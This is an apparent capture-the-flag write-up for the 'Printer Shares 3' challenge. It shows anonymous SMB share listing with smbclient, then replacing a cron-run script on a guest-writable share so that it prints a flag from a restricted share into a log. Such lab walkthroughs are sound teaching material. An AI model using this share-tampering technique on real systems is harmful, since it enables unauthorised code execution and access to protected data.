## Printer Shares 3<br>${\color{grey}\scriptsize General\ Skills}$

### Description
I accidentally left the debug script in place… Well, I think that's fine - No one could possibly access my super secure directory

two printers are on \<PORT\>, one private, one public.

you can try $ nc -vz xebec.cylabacademy.net \<PORT\>

### To Summarize
In the challenge the SMB server has two disk shares, namely `shares` and `secure-shares`. The flag will be found in the latter. Inside `shares` there is a `script.sh` that runs every minute and the run output is stored in `cron.log`. So we need to modify `script.sh` so that it will print the flag value into `cron.log`

### Solution
- Run `nc -vz xebec.cylabacademy.net <PORT>` to get the SMB server `IP_ADDR`
- Get the list of disk shares:
    ```bash
    smbclient -L //<IP_ADDR> -p <PORT> -N

    #OUTPUT:
    #	Sharename       Type      Comment
    #	---------       ----      -------
    #	shares          Disk      Public Share With Guests
    #	secure-shares   Disk      Printer for internal usage only
    #	IPC$            IPC       IPC Service (Samba 4.19.5-Ubuntu)
    ```
- Enter `shares` and get `script.sh`:
    ```
    $ smbclient //<IP_ADDR>/shares -p <PORT> -N
    smb: \> get script.sh
    getting file \script.sh of size 49 as script.sh (0.0 KiloBytes/sec) (average 0.0 KiloBytes/sec)
    ```
- Modify `script.sh` to read the flag
- Now put `script.sh` to `shares`. Wait a minute and get `cron.log`:
    ```
    $ smbclient //<IP_ADDR>/shares -p <PORT> -N
    smb: \> put script.sh
    putting file script.sh as \script.sh (0.1 kB/s) (average 0.1 kB/s)
    smb: \> get cron.log
    getting file \cron.log of size 338 as cron.log (0.3 KiloBytes/sec) (average 0.1 KiloBytes/sec)
    ```
- Read `cron.log` to get the flag